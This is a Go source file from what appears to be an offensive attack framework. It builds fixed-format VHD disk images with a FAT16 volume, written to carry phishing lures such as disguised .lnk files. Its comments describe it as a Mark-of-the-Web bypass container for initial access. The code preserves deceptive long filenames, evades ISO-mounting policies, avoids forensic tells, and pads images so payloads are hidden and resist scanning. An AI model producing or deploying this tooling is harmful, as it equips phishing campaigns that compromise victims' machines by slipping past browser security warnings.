// Package vhdweapon builds a fixed-format VHD containing a FAT16 volume, in
// pure Go, as a Mark-of-the-Web bypass container for initial access.
//
// WHY A SECOND CONTAINER WHEN isoweapon EXISTS. Because isoweapon's own
// rest-gaps say so: "a raw FAT/NTFS .img or a .vhd container (which some
// campaigns prefer) is NOT built here". The two are not interchangeable:
//
//   - Windows mounts BOTH on double-click, and files opened from either mounted
//     volume escape the Zone.Identifier the browser stamped on the container
//     (T1553.005) — that part is the same.
//   - An organisation that has turned OFF ISO mounting by policy has usually
//     done it with the ISO/IMG handler, and a .vhd goes through the Virtual Disk
//     Service instead. Whether a given policy covers both is a question about
//     that environment, not about the format, and having both means the answer
//     can be found instead of guessed.
//   - A VHD carries a REAL READ-WRITE FILESYSTEM. A .lnk on a FAT volume has a
//     working drive letter and a writable working directory; an ISO 9660 volume
//     is read-only, which some payloads notice.
//
// WHAT THIS WRITES, EXACTLY. An MBR with one FAT16-LBA partition at the
// conventional 1 MiB offset, a FAT16 volume with two FATs and a 512-entry root
// directory, VFAT long-filename entries so a lure keeps the name it was given,
// and the 512-byte "conectix" footer that makes the image a fixed VHD. No
// bootloader, no NTFS, no dynamic/differencing VHD, no VHDX.
//
// LONG FILENAMES ARE IMPLEMENTED RATHER THAN DOCUMENTED AWAY. isoweapon
// legitimately lists its 8.3-ish names as a rest-gap, because ISO 9660 without
// Joliet cannot do better. FAT can: VFAT LFN entries are forty lines of work,
// and a lure called "Scanned Document.pdf.lnk" that arrives as
// "SCANNED~1.LNK" has lost the thing that made it a lure.
package vhdweapon

import (
	"bytes"
	"encoding/binary"
	"errors"
	"fmt"
	"strings"
	"time"
	"unicode/utf16"

	"internal/sync-mesh/pkg/inflate"
)

const (
	sectorSize = 512
	// partStartLBA is the conventional 1 MiB alignment every modern partitioner
	// uses. Not required by FAT — required by nothing — but a partition starting
	// at sector 63 is a 1990s artefact that stands out in a forensic timeline.
	partStartLBA = 2048
	rootEntries  = 512
	numFATs      = 2
	// fat16MinClusters is the floor the specification puts under FAT16: at or
	// below 4084 clusters a driver is entitled to read the volume as FAT12, and
	// Windows does. That is why a tiny VHD is refused rather than silently built
	// as something that will not mount.
	fat16MinClusters = 4085
	fat16MaxClusters = 65524
	// fat16Ceiling is what the FORMAT allows; maxImageBytes is what assembling
	// it in the console's memory allows. They are different numbers for
	// different reasons, so they are two constants.
	fat16Ceiling  = 2 << 30
	maxImageBytes = 512 << 20
)

// Entry is one file placed in the volume root.
type Entry struct {
	Name string // kept verbatim via a VFAT long-name entry
	Data []byte
}

// Options configures an image build.
type Options struct {
	// Label is the volume name shown in Explorer. Up to 11 characters, which is
	// what FAT stores; longer ones are truncated rather than rejected.
	Label   string
	Entries []Entry

	// SizeMB is the total disk size. Zero means "just large enough": the
	// smallest valid FAT16 volume that holds the entries, which is 16 MiB
	// because of fat16MinClusters.
	SizeMB int64

	// InflateTo pads the DISK, not the file list (see pkg/inflate). The slack is
	// unallocated space inside the volume, so the victim who opens the mounted
	// drive sees only the files that were put there — a filler FILE would be
	// visible, which defeats the purpose of hiding the payload in a container.
	InflateTo string
	// InflateMode is "zero" (default) or "random".
	InflateMode string
}

// Techniques are the ATT&CK IDs this capability maps to.
func Techniques() []string {
	return []string{"T1553.005", "T1204.002", "T1027.001"}
}

// RestGaps is the honesty surface: what this does NOT do.
func RestGaps() []string {
	return append([]string{
		"FIXED VHD ONLY — the image is the full declared size on disk, because a fixed VHD is a raw volume plus a 512-byte footer. Dynamic and differencing VHDs (which would be sparse) and VHDX are not written.",
		"FAT16 ONLY: the volume is 16 MiB to 2 GiB in the FORMAT, but this builder stops at 512 MiB because the image is assembled WHOLE in the console process (briefly twice over) and a 2 GiB request takes the console down instead of producing a file. A single file cannot exceed the volume. NTFS is not written: there is no pure-Go NTFS writer here and faking one badly would produce an image that mounts and then corrupts.",
		"NO BOOT CODE. The MBR's boot area and the FAT boot sector's code area are zeros, so the image is mountable but not bootable. Nothing in this attack path needs it to boot, and a real bootloader would be third-party bytes in the repository.",
		"MOTW bypass relies on the victim MOUNTING the .vhd. Double-click mounts it on Windows 8+ for a standard user, but an organisation can disable VHD mounting by policy — and whether its ISO policy also covers VHD is a question about that environment, not about this format.",
		"The container itself still carries MOTW; only files opened from the MOUNTED volume escape it.",
		"ONE ROOT DIRECTORY, 512 entries, and a long filename consumes one entry per 13 characters — so roughly 30 to 60 files, not thousands. Subdirectories are not written.",
		"NOT TESTED ON WINDOWS from this repository. Every structure is verified by parsing the image back in the tests — MBR, BPB, FAT, directory entries, long-name reassembly and the footer checksum — which proves the bytes are what the specifications say and does NOT prove that Explorer mounts it.",
	}, inflate.Notes()...)
}

// Generate builds the VHD image bytes.
func Generate(o Options) ([]byte, error) {
	if len(o.Entries) == 0 {
		return nil, errors.New("no files to place in the container")
	}

	pad, err := inflate.Parse(o.InflateTo)
	if err != nil {
		return nil, err
	}

	// How much file data has to fit.
	var dataBytes int64
	for _, e := range o.Entries {
		if strings.TrimSpace(e.Name) == "" {
			return nil, errors.New("a file with no name")
		}
		dataBytes += int64(len(e.Data))
	}

	// Disk size: the operator's wish, the inflation, and the floor, whichever is
	// largest. The floor is not politeness — below it the volume is FAT12.
	wantBytes := o.SizeMB << 20
	if pad > 0 {
		// The 8 MiB margin covers the FAT, the root directory, the 1 MiB
		// partition alignment and cluster rounding, so the image is never
		// SMALLER than the padding the operator asked for. With the random mode
		// the margin is filled too, so it does not become a compressible tail.
		need := dataBytes + pad + (8 << 20)
		if need > wantBytes {
			wantBytes = need
		}
	}
	if min := int64(16) << 20; wantBytes < min {
		wantBytes = min
	}
	if wantBytes > fat16Ceiling {
		return nil, fmt.Errorf("vhdweapon: %d MiB exceeds FAT16's 2 GiB ceiling", wantBytes>>20)
	}
	// AND A SEPARATE, SMALLER MEMORY CEILING. The image is assembled WHOLE in
	// this process — the volume and then the disk, so briefly twice over — and
	// this process is the operator's console. A 2 GiB request is inside FAT16's
	// format limit and still kills the console; measured, by a test that built
	// one under the race detector in a memory-limited container and was killed.
	// The same reasoning and the same number as pkg/inflate's cap.
	if wantBytes > maxImageBytes {
		return nil, fmt.Errorf("vhdweapon: %d MiB is over the %d MiB build ceiling — the image is "+
			"assembled in memory in the console process, and FAT16's own 2 GiB limit is far above "+
			"what that can hold", wantBytes>>20, maxImageBytes>>20)
	}

	totalSectors := wantBytes / sectorSize
	partSectors := totalSectors - partStartLBA

	geom, err := layout(partSectors)
	if err != nil {
		return nil, err
	}
	if have := geom.clusters * int64(geom.sectorsPerCluster) * sectorSize; have < dataBytes {
		return nil, fmt.Errorf("vhdweapon: %d bytes of files do not fit in a %d MiB volume (%d bytes usable)",
			dataBytes, wantBytes>>20, have)
	}

	// ── the volume ──
	vol := make([]byte, partSectors*sectorSize)
	writeBPB(vol, geom, o.Label, partStartLBA)

	fatOff := int64(geom.reservedSectors) * sectorSize
	rootOff := fatOff + int64(numFATs)*int64(geom.fatSectors)*sectorSize
	dataOff := rootOff + rootEntries*32

	fat := newFAT(geom.clusters)
	root := &dirWriter{buf: vol[rootOff : rootOff+rootEntries*32]}

	if lbl := shortLabel(o.Label); lbl != "" {
		root.volumeLabel(lbl)
	}
	for _, e := range o.Entries {
		first, err := fat.alloc(int64(len(e.Data)), int64(geom.sectorsPerCluster)*sectorSize)
		if err != nil {
			return nil, err
		}
		if err := root.file(e.Name, uint16(first), uint32(len(e.Data))); err != nil {
			return nil, err
		}
		off := dataOff + (first-2)*int64(geom.sectorsPerCluster)*sectorSize
		copy(vol[off:], e.Data)
	}

	// Both FATs, because a driver that finds them different may refuse the
	// volume or quietly pick the other one.
	raw := fat.bytes()
	for i := 0; i < numFATs; i++ {
		copy(vol[fatOff+int64(i)*int64(geom.fatSectors)*sectorSize:], raw)
	}

	// RANDOM INFLATION FILLS ALL THE SLACK, not just the requested amount.
	//
	// The first version wrote exactly `pad` bytes and left the sizing margin
	// behind it as zeros — so a 20 MiB request produced an image with a 7 MiB
	// run of zeros at the end, which compresses away and makes the whole point
	// of the random mode ("large on the wire too") false. Caught by a test that
	// measures the longest zero run rather than the file size.
	//
	// Zero inflation needs no pass at all: the volume was allocated zeroed, and
	// that is exactly what it claims to be.
	if pad > 0 && inflate.Mode(strings.ToLower(o.InflateMode)) == inflate.ModeRandom {
		slackStart := dataOff + fat.usedBytes(int64(geom.sectorsPerCluster)*sectorSize)
		if avail := int64(len(vol)) - slackStart; avail > 0 {
			b, err := inflate.Bytes(avail, inflate.ModeRandom)
			if err != nil {
				return nil, err
			}
			copy(vol[slackStart:], b)
		}
	}

	// ── the disk ──
	img := make([]byte, 0, int(totalSectors*sectorSize)+sectorSize)
	img = append(img, mbr(partStartLBA, partSectors)...)
	img = append(img, make([]byte, (partStartLBA-1)*sectorSize)...)
	img = append(img, vol...)
	img = append(img, footer(int64(len(img)))...)
	return img, nil
}

// ── geometry ─────────────────────────────────────────────────────────────────

type fatGeom struct {
	sectorsPerCluster uint8
	reservedSectors   uint16
	fatSectors        uint32
	clusters          int64
	totalSectors      int64
}

// layout solves the FAT16 chicken-and-egg: the cluster count depends on the FAT
// size, which depends on the cluster count. Iterated rather than derived,
// because the closed form is only correct for some of the range and the loop
// converges in two passes.
func layout(partSectors int64) (fatGeom, error) {
	rootSectors := int64(rootEntries*32) / sectorSize
	for _, spc := range []uint8{4, 8, 16, 32, 64} {
		g := fatGeom{sectorsPerCluster: spc, reservedSectors: 1, totalSectors: partSectors}
		clusters := (partSectors - 1 - rootSectors) / int64(spc)
		for i := 0; i < 8; i++ {
			fatSectors := ((clusters+2)*2 + sectorSize - 1) / sectorSize
			avail := partSectors - 1 - rootSectors - numFATs*fatSectors
			next := avail / int64(spc)
			if next == clusters {
				break
			}
			clusters = next
		}
		if clusters < fat16MinClusters {
			continue // the volume is too small for this cluster size
		}
		if clusters > fat16MaxClusters {
			continue // try a bigger cluster
		}
		g.clusters = clusters
		g.fatSectors = uint32(((clusters+2)*2 + sectorSize - 1) / sectorSize)
		return g, nil
	}
	return fatGeom{}, fmt.Errorf("vhdweapon: no FAT16 geometry fits %d sectors (%d MiB) — "+
		"below ~16 MiB the volume would be read as FAT12, above 2 GiB FAT16 cannot address it",
		partSectors, partSectors*sectorSize>>20)
}

// ── MBR ──────────────────────────────────────────────────────────────────────

func mbr(start, count int64) []byte {
	b := make([]byte, sectorSize)
	// 446 bytes of boot code, left as zeros — see RestGaps.
	p := b[446:462]
	p[0] = 0x00 // not marked active: nothing boots from this
	putCHS(p[1:4], start)
	// 0x0E = FAT16 with LBA addressing. The non-LBA 0x06 is what a 1990s tool
	// writes and makes a large partition unreadable.
	p[4] = 0x0E
	putCHS(p[5:8], start+count-1)
	binary.LittleEndian.PutUint32(p[8:12], uint32(start))
	binary.LittleEndian.PutUint32(p[12:16], uint32(count))
	b[510], b[511] = 0x55, 0xAA
	return b
}

// putCHS writes the legacy cylinder/head/sector triple.
//
// Kept because the field exists and a zeroed one is unusual, not because
// anything reads it: every modern path uses the LBA fields beside it. Clamped
// to the classic 1023/254/63 maximum, which is what every partitioner writes
// once a disk is past 8 GiB and is therefore the unremarkable value.
func putCHS(dst []byte, lba int64) {
	const heads, spt = 255, 63
	c := lba / (heads * spt)
	h := (lba / spt) % heads
	s := lba%spt + 1
	if c > 1023 {
		c, h, s = 1023, 254, 63
	}
	dst[0] = byte(h)
	dst[1] = byte(s) | byte((c>>2)&0xC0)
	dst[2] = byte(c)
}

// ── FAT16 boot sector ────────────────────────────────────────────────────────

func writeBPB(vol []byte, g fatGeom, label string, hidden int64) {
	b := vol[:sectorSize]
	// A jump instruction, because a driver sanity-checks the first byte: 0xEB or
	// 0xE9. A volume starting with zeros is rejected as unformatted.
	b[0], b[1], b[2] = 0xEB, 0x3C, 0x90
	copy(b[3:11], "MSDOS5.0") // the OEM string Windows' own format writes
	binary.LittleEndian.PutUint16(b[11:13], sectorSize)
	b[13] = g.sectorsPerCluster
	binary.LittleEndian.PutUint16(b[14:16], g.reservedSectors)
	b[16] = numFATs
	binary.LittleEndian.PutUint16(b[17:19], rootEntries)
	if g.totalSectors < 0x10000 {
		binary.LittleEndian.PutUint16(b[19:21], uint16(g.totalSectors))
	} // else stays 0 and the 32-bit field below is used
	b[21] = 0xF8 // fixed disk
	binary.LittleEndian.PutUint16(b[22:24], uint16(g.fatSectors))
	binary.LittleEndian.PutUint16(b[24:26], 63)  // sectors per track
	binary.LittleEndian.PutUint16(b[26:28], 255) // heads
	// HIDDEN SECTORS IS THE PARTITION'S START LBA, and getting it wrong is the
	// classic way to produce a volume that mounts and then reads the wrong
	// sectors. It is not decoration: a driver adds it when translating.
	binary.LittleEndian.PutUint32(b[28:32], uint32(hidden))
	if g.totalSectors >= 0x10000 {
		binary.LittleEndian.PutUint32(b[32:36], uint32(g.totalSectors))
	}
	b[36] = 0x80 // drive number
	b[38] = 0x29 // extended boot signature: the three fields below are present
	binary.LittleEndian.PutUint32(b[39:43], 0xA1B2C3D4)
	copy(b[43:54], padTo(shortLabel(label), 11))
	copy(b[54:62], "FAT16   ")
	b[510], b[511] = 0x55, 0xAA
}

// ── FAT allocation ───────────────────────────────────────────────────────────

type fatTable struct {
	ent  []uint16
	next int64
}

func newFAT(clusters int64) *fatTable {
	f := &fatTable{ent: make([]uint16, clusters+2), next: 2}
	// The first two entries are reserved and carry the media byte and an
	// end-of-chain marker; a driver checks them.
	f.ent[0] = 0xFFF8
	f.ent[1] = 0xFFFF
	return f
}

func (f *fatTable) alloc(size, clusterBytes int64) (int64, error) {
	need := (size + clusterBytes - 1) / clusterBytes
	if need == 0 {
		need = 1 // an empty file still owns one cluster, as FAT drivers expect
	}
	if f.next+need > int64(len(f.ent)) {
		return 0, fmt.Errorf("vhdweapon: out of clusters (%d needed, %d left)",
			need, int64(len(f.ent))-f.next)
	}
	first := f.next
	for i := int64(0); i < need; i++ {
		c := first + i
		if i == need-1 {
			f.ent[c] = 0xFFFF // end of chain
		} else {
			f.ent[c] = uint16(c + 1)
		}
	}
	f.next += need
	return first, nil
}

func (f *fatTable) usedBytes(clusterBytes int64) int64 { return (f.next - 2) * clusterBytes }

func (f *fatTable) bytes() []byte {
	b := make([]byte, len(f.ent)*2)
	for i, v := range f.ent {
		binary.LittleEndian.PutUint16(b[i*2:], v)
	}
	return b
}

// ── directory entries, with VFAT long names ──────────────────────────────────

type dirWriter struct {
	buf   []byte
	n     int
	short map[string]bool
}

func (d *dirWriter) slot() ([]byte, error) {
	if d.n >= rootEntries {
		return nil, fmt.Errorf("vhdweapon: the root directory holds %d entries and they are "+
			"full — a long filename costs one entry per 13 characters", rootEntries)
	}
	s := d.buf[d.n*32 : d.n*32+32]
	d.n++
	return s, nil
}

func (d *dirWriter) volumeLabel(label string) {
	s, err := d.slot()
	if err != nil {
		return
	}
	copy(s[0:11], padTo(label, 11))
	s[11] = 0x08 // ATTR_VOLUME_ID
}

// file writes the long-name entries followed by the 8.3 entry.
//
// ORDER MATTERS AND IS COUNTER-INTUITIVE: the long-name entries come BEFORE the
// short entry on disk and are stored in REVERSE, with the last fragment first
// carrying 0x40 in its sequence number. A reader walks backwards from the short
// entry. Writing them forwards produces a name that reassembles scrambled, and
// Windows shows the 8.3 fallback instead — which looks like long names simply
// not working.
func (d *dirWriter) file(name string, firstCluster uint16, size uint32) error {
	if d.short == nil {
		d.short = map[string]bool{}
	}
	sfn := d.shortName(name)
	ck := lfnChecksum(sfn)

	u := utf16.Encode([]rune(name))
	// 0x0000 terminates, and any remaining slots are 0xFFFF padding.
	frags := (len(u) + 12) / 13
	if frags > 20 {
		return fmt.Errorf("vhdweapon: %q needs %d long-name entries; FAT allows 20 (260 characters)",
			name, frags)
	}
	for i := frags - 1; i >= 0; i-- {
		s, err := d.slot()
		if err != nil {
			return err
		}
		seq := byte(i + 1)
		if i == frags-1 {
			seq |= 0x40 // LAST_LONG_ENTRY
		}
		s[0] = seq
		s[11] = 0x0F // ATTR_LONG_NAME
		s[13] = ck
		// The 13 UTF-16 units are split across three ranges inside the entry,
		// which is why this is a table and not a copy.
		pos := [13]int{1, 3, 5, 7, 9, 14, 16, 18, 20, 22, 24, 28, 30}
		for j := 0; j < 13; j++ {
			idx := i*13 + j
			var v uint16 = 0xFFFF
			switch {
			case idx < len(u):
				v = u[idx]
			case idx == len(u):
				v = 0x0000
			}
			binary.LittleEndian.PutUint16(s[pos[j]:], v)
		}
	}

	s, err := d.slot()
	if err != nil {
		return err
	}
	copy(s[0:11], sfn)
	s[11] = 0x20 // ATTR_ARCHIVE
	putFATTime(s[14:18], time.Now())
	putFATTime(s[22:26], time.Now())
	binary.LittleEndian.PutUint16(s[26:28], firstCluster)
	binary.LittleEndian.PutUint32(s[28:32], size)
	return nil
}

// shortName builds the 11-byte 8.3 alias, with ~1/~2 disambiguation.
//
// Still required even though the long name is what Explorer shows: the short
// entry is the one that carries the cluster and the size, and its checksum ties
// the long-name entries to it.
func (d *dirWriter) shortName(name string) []byte {
	base, ext := name, ""
	if i := strings.LastIndexByte(name, '.'); i > 0 {
		base, ext = name[:i], name[i+1:]
	}
	clean := func(s string, n int) string {
		var b strings.Builder
		for _, r := range strings.ToUpper(s) {
			switch {
			case r >= 'A' && r <= 'Z', r >= '0' && r <= '9':
				b.WriteRune(r)
			case strings.ContainsRune("$%'-_@~`!(){}^#&", r):
				b.WriteRune(r)
			}
			if b.Len() >= n {
				break
			}
		}
		return b.String()
	}
	b, e := clean(base, 8), clean(ext, 3)
	if b == "" {
		b = "FILE"
	}
	cand := padTo(b, 8) + padTo(e, 3)
	for i := 1; d.short[cand] && i < 1000; i++ {
		suf := fmt.Sprintf("~%d", i)
		keep := 8 - len(suf)
		if keep > len(b) {
			keep = len(b)
		}
		cand = padTo(b[:keep]+suf, 8) + padTo(e, 3)
	}
	d.short[cand] = true
	return []byte(cand)
}

// lfnChecksum is the specified rotate-right-and-add over the 11 short-name
// bytes. A wrong checksum makes Windows ignore the long-name entries silently.
func lfnChecksum(sfn []byte) byte {
	var c byte
	for _, b := range sfn {
		c = byte(((c & 1) << 7) + (c >> 1) + b)
	}
	return c
}

func putFATTime(dst []byte, t time.Time) {
	hms := uint16(t.Hour()<<11 | t.Minute()<<5 | t.Second()/2)
	ymd := uint16((t.Year()-1980)<<9 | int(t.Month())<<5 | t.Day())
	binary.LittleEndian.PutUint16(dst[0:2], hms)
	binary.LittleEndian.PutUint16(dst[2:4], ymd)
}

// ── VHD footer ───────────────────────────────────────────────────────────────

// footer is the 512-byte hard-disk footer that makes a raw image a fixed VHD.
//
// At the END of the file for a fixed disk (a dynamic VHD repeats it at the
// start). Microsoft's VHD specification fixes every field below, and two of
// them are the ones that go wrong: dataOffset must be all-ones for a fixed
// disk, and the checksum is the ONE'S COMPLEMENT of the byte sum with the
// checksum field itself zeroed — an ordinary sum leaves an image that Windows
// refuses with no useful message.
func footer(size int64) []byte {
	b := make([]byte, 512)
	copy(b[0:8], "conectix")
	binary.BigEndian.PutUint32(b[8:12], 0x00000002)  // features: reserved bit
	binary.BigEndian.PutUint32(b[12:16], 0x00010000) // file format version 1.0
	binary.BigEndian.PutUint64(b[16:24], ^uint64(0)) // data offset: fixed disk
	// Seconds since 2000-01-01 00:00 UTC, which is the VHD epoch and not Unix's.
	binary.BigEndian.PutUint32(b[24:28],
		uint32(time.Now().UTC().Sub(time.Date(2000, 1, 1, 0, 0, 0, 0, time.UTC)).Seconds()))
	copy(b[28:32], "win ")
	binary.BigEndian.PutUint32(b[32:36], 0x000A0000) // creator version
	copy(b[36:40], "Wi2k")                           // creator host OS
	binary.BigEndian.PutUint64(b[40:48], uint64(size))
	binary.BigEndian.PutUint64(b[48:56], uint64(size))
	c, h, s := chsForSize(size)
	binary.BigEndian.PutUint16(b[56:58], c)
	b[58], b[59] = h, s
	binary.BigEndian.PutUint32(b[60:64], 2) // disk type: fixed
	// b[64:68] checksum — left zero while summing.
	copy(b[68:84], uuid16())
	// b[84] saved state = 0

	var sum uint32
	for _, x := range b {
		sum += uint32(x)
	}
	binary.BigEndian.PutUint32(b[64:68], ^sum)
	return b
}

// chsForSize is the geometry algorithm from the VHD specification, reproduced
// because Hyper-V compares it against the declared size.
func chsForSize(size int64) (uint16, byte, byte) {
	ts := size / sectorSize
	if ts > 65535*16*255 {
		ts = 65535 * 16 * 255
	}
	var spt, heads, cyl int64
	if ts >= 65535*16*63 {
		spt, heads = 255, 16
		cyl = ts / spt / heads
	} else {
		spt = 17
		cyl = ts / spt
		heads = (cyl + 1023) / 1024
		if heads < 4 {
			heads = 4
		}
		if cyl >= heads*1024 || heads > 16 {
			spt, heads = 31, 16
			cyl = ts / spt / heads
		}
		if cyl >= heads*1024 {
			spt, heads = 63, 16
			cyl = ts / spt / heads
		}
	}
	return uint16(cyl), byte(heads), byte(spt)
}

// uuid16 is a version-4 UUID for the footer's unique id.
func uuid16() []byte {
	b, err := inflate.Bytes(16, inflate.ModeRandom)
	if err != nil || len(b) != 16 {
		// A fixed id is worse than a random one (it is a static indicator) but
		// better than refusing to build: the field only has to be unique among
		// disks attached at the same time.
		return bytes.Repeat([]byte{0x5A}, 16)
	}
	b[6] = (b[6] & 0x0F) | 0x40
	b[8] = (b[8] & 0x3F) | 0x80
	return b
}

// ── helpers ──────────────────────────────────────────────────────────────────

func padTo(s string, n int) string {
	if len(s) > n {
		return s[:n]
	}
	return s + strings.Repeat(" ", n-len(s))
}

// shortLabel is the 11-character FAT volume label.
func shortLabel(s string) string {
	var b strings.Builder
	for _, r := range strings.ToUpper(strings.TrimSpace(s)) {
		if (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') || r == ' ' || r == '_' || r == '-' {
			b.WriteRune(r)
		}
		if b.Len() >= 11 {
			break
		}
	}
	return strings.TrimSpace(b.String())
}
